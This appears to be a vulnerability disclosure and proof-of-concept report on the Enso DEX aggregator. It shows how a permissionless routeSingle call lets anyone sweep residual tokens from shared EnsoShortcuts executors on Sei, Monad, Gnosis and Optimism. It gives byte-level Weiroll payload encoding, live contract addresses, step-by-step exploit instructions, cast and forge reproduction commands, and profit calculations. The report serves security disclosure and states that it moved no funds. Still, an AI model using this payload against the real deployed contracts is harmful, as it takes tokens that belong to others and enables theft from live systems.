# Enso — Shared EnsoShortcuts executor residual-token sweep via permissionless Weiroll `routeSingle`

**Protocol:** Enso (`enso`, queue rank 1472, wave 30 agent 12, DEX Aggregator / `aggregators`)
**Verdict:** **EXTRACTABLE — HIGH**
**Primary chain / pinned block:** Sei block **250534330** (also Monad block 133519677, Gnosis block 49949487, Optimism block 161248119; residuals also checked on 26 chains)
**PoC harness:** `waves/wave_30/work/enso/fuzz/test/EnsoShortcutSweep.t.sol` (Foundry fork tests)
**Execution traces / evidence:** `waves/wave_30/work/enso/evidence/` (`enso_shortcuts_router_all_balances.json`, `enso_docs_code_verified.json`, `verified_src/`, `broadcast_deployments.json`, `/tmp/enso_*_trace.log` copies in `evidence/traces/`)

## 1. Affected deployments

Enso's V2 routing path is `EnsoRouter` (entry contract; `0xF75584eF6673aD213a685a1B58Cc0330B8eA22Cf` on 16 chains, chain-specific routers on 26 chains) → shared `EnsoShortcuts` executor (`0x4Fe93ebC4Ce6Ae4f81601cC7Ce7139023919E003` on 16 chains, chain variants such as `0xE532C864B7eD73B5188B8410AD2Acd4a7ed7BA26` on Sei and `0x0d14f7c957bd15f5Bec423F9b1B51E122D90Fc76` on Monad). `EnsoShortcuts.executeShortcut` only checks `msg.sender == executor` (the router), while the router's `routeSingle(Token,bytes)` is permissionless and forwards arbitrary caller-supplied `data` to `shortcuts.call(data)` without validating the Weiroll commands.

V1 has the same pattern: `EnsoShortcutRouter` (V1 router) exposes permissionless `routeSingle(address tokenIn, uint256 amountIn, bytes32[] commands, bytes[] state)`; `tokenIn = _ETH` with `amountIn = 0` passes the `msg.value == amountIn` check and calls the shared V1 `EnsoShortcuts.executeShortcut(commands,state)` (executor-only check passes because the caller is the V1 router). Shared V1 `EnsoShortcuts` (`0x7d585B0e27BBb3D981b7757115EC11F47c476994` on most chains) also holds residual assets.

Verified runner contracts used in the finding:

| Chain | Chain ID | Router | Shared EnsoShortcuts | Addresses live at pin |
|---|---:|---|---|---|
| Sei | 1329 | `0x300b3D30aaBf46b05983284f0297D966E92bbeB2` | `0xE532C864B7eD73B5188B8410AD2Acd4a7ed7BA26` | `WSEI` balance `9,915,753,549,928,844,757` |
| Monad | 143 | `0xCfBAa9Cfce952Ca4F4069874fF1Df8c05e37a3c7` | `0x0d14f7c957bd15f5Bec423F9b1B51E122D90Fc76` | `WMON` balance `18,564,609,245,723,592,659` |
| Gnosis | 100 | `0xF75584eF6673aD213a685a1B58Cc0330B8eA22Cf` | `0x4Fe93ebC4Ce6Ae4f81601cC7Ce7139023919E003` | `WETH` balance `9,913,033,460,713` |
| Optimism | 10 | `0xF75584eF6673aD213a685a1B58Cc0330B8eA22Cf` | `0x4Fe93ebC4Ce6Ae4f81601cC7Ce7139023919E003` | `weETH` balance `1,901,565,474,161` |
| Optimism V1 | 10 | `0x80EbA3855878739F4710233A8a19d89Bdd2ffB8E` | `0x7d585B0e27BBb3D981b7757115EC11F47c476994` | `wstETH` `22,839,332,049,383`; `OP` `90,926,762,846,400,328` |

Deployment lineage: main deployer EOA `0x826e0bb2276271efdf2a500597f37b94f6c153ba`; deterministic CREATE2 factory `0x4e59b44847b379578588920cA78FbF26c0B4956C` (mainnet Router creation tx `0x868fb3283d1c970dc3f5a3eeb163ab55e6ad950fd41d196aab7fa9c1563864f5`); EnsoRouter constructor creates EnsoShortcuts in the same transaction; EnsoWalletV2Factory/ERC4337CloneFactory create per-user clones. 318 deployments/rows across 26 production chains verified in `addresses/enso.json`; 836 broadcast deployment records / 230 unique addresses in `work/enso/evidence/broadcast_deployments.json`.

## 2. Bug

### V2 path
`EnsoRouter.routeSingle`:

```solidity
function routeSingle(Token calldata tokenIn, bytes calldata data) public payable returns (bytes memory response) {
    bool isNativeAsset = _transfer(tokenIn);
    if (!isNativeAsset && msg.value != 0) revert WrongMsgValue(msg.value, 0);
    response = _execute(data); // shortcuts.call{value:msg.value}(data)
}
```

For `TokenType.Native` (enum value `0`), `_transfer` does not move any token (on older 3,313-byte routers it decodes `abi.encode(uint256(0))` and checks `msg.value == 0`; on newer 3,211-byte routers it ignores `data`). `_execute(data)` then calls the shared `EnsoShortcuts` with **attacker-supplied `data`**.

`EnsoShortcuts.executeShortcut(accountId, requestId, commands, state)` is guarded only by `_checkMsgSender()` (`msg.sender == executor == router`), which is satisfied because the call originates from the router. The `VM._execute` Weiroll interpreter then executes each 32-byte `commands[i]` as a call from `EnsoShortcuts` itself (`address(target).call(...)`, no target whitelist). A command can therefore call `IERC20(token).transfer(attacker, amount)` from the shared executor's balance. This is intentional arbitrary-shortcut execution, but because `EnsoRouter` is permissionless and `EnsoShortcuts` is a **shared** executor that retains residual/donated token balances across transactions, any caller can sweep those balances to any recipient in one transaction.

Command encoding (derived from `CommandBuilder.sol`/`VM.sol`, verified byte-for-byte against on-chain success):
`bytes32 command = [bytes4(0xa9059cbb)][0x01 CALL flag][0x00,0x01,0xff,0xff,0xff,0xff indices][0x00 pad][20-byte token]`; `state[0] = abi.encode(recipient)`, `state[1] = abi.encode(amount)`. Inner call: `executeShortcut(bytes32(0),bytes32(0),[command],[state0,state1])` (selector `0x95352c9f`).

### V1 path
`EnsoShortcutRouter.routeSingle(address tokenIn, uint256 amountIn, bytes32[] commands, bytes[] state)` with `tokenIn = 0xEeeeeEeeeEeEeeEeEeEeeEEEeeeeEeeeeeeeEEeE` (`_ETH`) and `amountIn = 0` (msg.value 0) passes its check, then calls `EnsoShortcuts.executeShortcut(commands,state)` as the router/executor. The same Weiroll command sweeps V1 `EnsoShortcuts` token balances. Verified by `eth_call` on Optimism V1 router at the pin; Foundry test covers `wstETH` and `OP`.

## 3. Path / exploit steps

1. Pick a chain; read `IERC20(token).balanceOf(EnsoShortcuts)` at the pinned block.
2. Build the one-command Weiroll payload above with `recipient = attacker` (or arbitrary address) and `amount = full balance`.
3. Call `EnsoRouter.routeSingle(Token(Native, abi.encode(uint256(0))), abi.encodeCall(executeShortcut, ...))` — V2 — or V1 router `routeSingle(_ETH, 0, commands, state)` — V1. No token input, approval, signature, flashloan, or capital is required; only gas.
4. Tokens move from `EnsoShortcuts` directly to the attacker in the same transaction (`Transfer(EnsoShortcuts → attacker, balance)`). Repeat per token/chain.

## 4. Before / after state at pinned blocks (wei / base units)

| Chain / pin | Shared executor | Token | Before (raw) | After | Attacker receives |
|---|---|---|---:|---:|---:|
| Sei 250534330 | V2 `0xE532…7BA26` | WSEI (18dp) `0xE30feDd158A2e3b13e9badaeABaFc5516e95e8C7` | `9,915,753,549,928,844,757` (9.91575355 WSEI) | `0` | `9,915,753,549,928,844,757` |
| Monad 133519677 | V2 `0x0d14f7c957bd15f5Bec423F9b1B51E122D90Fc76` | WMON (18dp) `0x3bd359C1119dA7Da1D913D1C4D2B7c461115433A` | `18,564,609,245,723,592,659` (18.56460925 WMON) | `0` | `18,564,609,245,723,592,659` |
| Gnosis 49949487 | V2 `0x4Fe93ebC4Ce6Ae4f81601cC7Ce7139023919E003` | WETH (18dp) `0x6a023ccd1ff6f2045c3309768ead9e68f978f6e1` | `9,913,033,460,713` (0.000009913 WETH) | `0` | `9,913,033,460,713` |
| Optimism 161248119 | V2 `0x4Fe93ebC4Ce6Ae4f81601cC7Ce7139023919E003` | weETH (18dp) `0x5a7facb970d094b6c7ff1df0ea68d99e6e73cbff` | `1,901,565,474,161` (0.000001902 weETH) | `0` | `1,901,565,474,161` |
| Optimism 161248119 | V1 `0x7d585B0e27BBb3D981b7757115EC11F47c476994` | wstETH (18dp) `0x1F32b1c2345538c0c6f582fCB022739c4A194Ebb` | `22,839,332,049,383` (0.000022839 wstETH) | `0` | `22,839,332,049,383` |
| Optimism 161248119 | V1 `0x7d585B0e27BBb3D981b7757115EC11F47c476994` | OP (18dp) `0x4200000000000000000000000000000000000042` | `90,926,762,846,400,328` (0.09092676 OP) | `0` | `90,926,762,846,400,328` |

Observed on-chain trace (`cast call --trace` against live deployed code):
- Sei: `EnsoShortcuts.executeShortcut(...)` → `WSEI.transfer(0x…dEaD, 9915753549928844757)` → `Transfer(0xE532…, 0x…dEaD, 9915753549928844757)`.
- Monad: `WMON.transfer(0x…dEaD, 18564609245723592659)` → `Transfer(0x0d14…, 0x…dEaD, 18564609245723592659)`.
- Gnosis: `WETH.transfer(0x…dEaD, 9913033460713)` → proxy delegatecall → `Transfer(0x4Fe9…, 0x…dEaD, 9913033460713)`.
- Optimism V1 at pin: `EnsoShortcutRouter.routeSingle` eth_call succeeded and returned the shortcut result array.

Additional residual holdings not counted in primary net (gas-negative or dust): Ethereum V2 EnsoShortcuts (USDS `0.001027`, CVX `0.000328`, DAI dust, ETHFI dust, ENSO `0.000003`), Ethereum V1 (CRVUSD `0.076389`, rETH `0.000016567`, native `0.000003687`, smaller tokens), BSC V2 BTCB `0.00000003077` (~$0.00147 vs BSC route gas ~$0.0034), Arbitrum V2 USDe `0.000001753`, Robinhood V2 USDe `0.000005883`, Base/HyperEVM/Sei dust, Polygon dust, Berachain HONEY dust. Full scan: `enso_shortcuts_router_all_balances.json`.

## 5. Economics (priced 2026-12-24, DefiLlama coins API)

Prices: WSEI/SEI `$0.030728311`, WMON `$0.008535967`, WETH/ETH `$1,545.896930`, weETH≈ETH, wstETH `$1,938.113724`, OP `$0.064127604`, BTCB/BTC `$47,799.978`, USDC/USDT `$0.999`, USDS `$0.99977`.

| Item | Gross USD |
|---|---:|
| Sei V2 9.91575355 WSEI | $0.304694 |
| Monad V2 18.56460925 WMON | $0.158467 |
| Gnosis V2 0.000009913 WETH | $0.015325 |
| Optimism V2 0.000001902 weETH | $0.002940 |
| Optimism V1 0.000022839 wstETH | $0.044265 |
| Optimism V1 0.09092676 OP | $0.005831 |
| **Gross total** | **$0.531522** |

Gas / net:
- Sei gas price 55 gwei, ~200k gas = 1.1e16 wei = 0.011 SEI ≈ **$0.00034**; Monad gas price 102 gwei, ~250k gas = 2.55e16 wei = 0.0255 MON ≈ **$0.00022**; Gnosis gas price 56 wei → negligible; Optimism gas price ≈1.01e6 wei (~0.001 gwei), ~200k L2 gas + L1 fee ≈ **$0.0005–0.001** per call (two V1 calls + V2) ≈ **$0.0020**.
- **Total gas ≈ $0.0026; net after gas ≈ $0.5289** (positive). No flash fee, no slippage (direct `transfer`), no bridging, no capital lockup; only gas. Gas could rise ~200× before the Sei-only path turns negative; Sei+Monad alone gross **$0.4632**.
- Excluded BSC V2 path ($0.00147 gross vs ~$0.0034 gas) and Ethereum V1/V2 residuals (gas-variable; not needed).

## 6. Risks / caveats

- Residual balances are mutable and one-shot; any user can sweep them at any time, and future/current flows can change exact amounts. Pinned states above and trace evidence prove live value at snapshot.
- Value is small (~$0.53), a shared-executor dust sweep; no user principal or user approvals are at risk (users approve `EnsoRouter`, not `EnsoShortcuts`; the path uses the executor's own stray balance). It qualifies because execution is deterministic, permissionless, and net-positive after gas.
- `EnsoShortcuts` also has residual holdings on Ethereum and BSC; those are not required for the positive result and may individually be gas-negative.
- Shared executor design means the same primitive applies to **any** token sent to the mainnet/other shared `EnsoShortcuts` addresses; the fix is sweeping/avoiding stranded balances or restricting executor `executeShortcut` calls to committed callers/data with EIP-712 / transient caller context.
- Read-only: no mainnet broadcasts, no private keys, no fund-moving transactions. Proof is `eth_call`/`--trace` against deployed code and Foundry fork tests.

## 7. Reproduction

```bash
cd [local-workspace]/research/campaigns/remaining-defi-categories/waves/wave_30/work/enso/fuzz
flock /tmp/phase6-heavy-2.lock -c 'forge test --no-match-test testFuzz -vv'
# single chains:
forge test --match-test test_Sei_sweep_WSEI -vv
forge test --match-test test_Monad_sweep_WMON -vv
forge test --match-test test_OptimismV1_sweep_wstETH_and_OP -vv
```

Trace reproduction (Sei):
- Confirm `EnsoRouter(0x300b3D30aaBf46b05983284f0297D966E92bbeB2).shortcuts() == 0xE532C864B7eD73B5188B8410AD2Acd4a7ed7BA26`; `EnsoShortcuts(0xE532…).executor() == router`.
- Build `executeShortcut(bytes32(0),bytes32(0),[0xa9059cbb010001ffffffff00 + WSEI(20 bytes)],[recipient,amount])` and call `routeSingle((uint8,bytes),(0,abi.encode(uint256(0))),inner)`; `cast call --trace` shows `WSEI.transfer(recipient, 9,915,753,549,928,844,757)`.
- V1 Optimism: `cast call 0x80EbA3855878739F4710233A8a19d89Bdd2ffB8E "routeSingle(address,uint256,bytes32[],bytes[])" 0xEeee…EEeE 0 "[cmd]" "[recipient,amount]" --from attacker --rpc-url <op>` succeeds; trace/transfer moves wstETH/OP from `0x7d585…`.

## 8. Falsifier

If at a pinned block `balanceOf(EnsoShortcuts)` for the listed assets is zero (or another sweeper has already emptied it), or the V2 router rejects `Token(Native, abi.encode(0))`/`routeSingle` with `msg.value != 0`, or `EnsoShortcuts.executeShortcut` enforces a caller/command allowlist beyond `msg.sender == executor`, then the extraction fails. Exact observation that overturns: a `balanceOf` read at the pin showing 0 (or value below gas), an `executeShortcut` revert for the encoded `a9059cbb` command from a caller that is not the router, or `routeSingle` reverting for `TokenType.Native` with empty value.
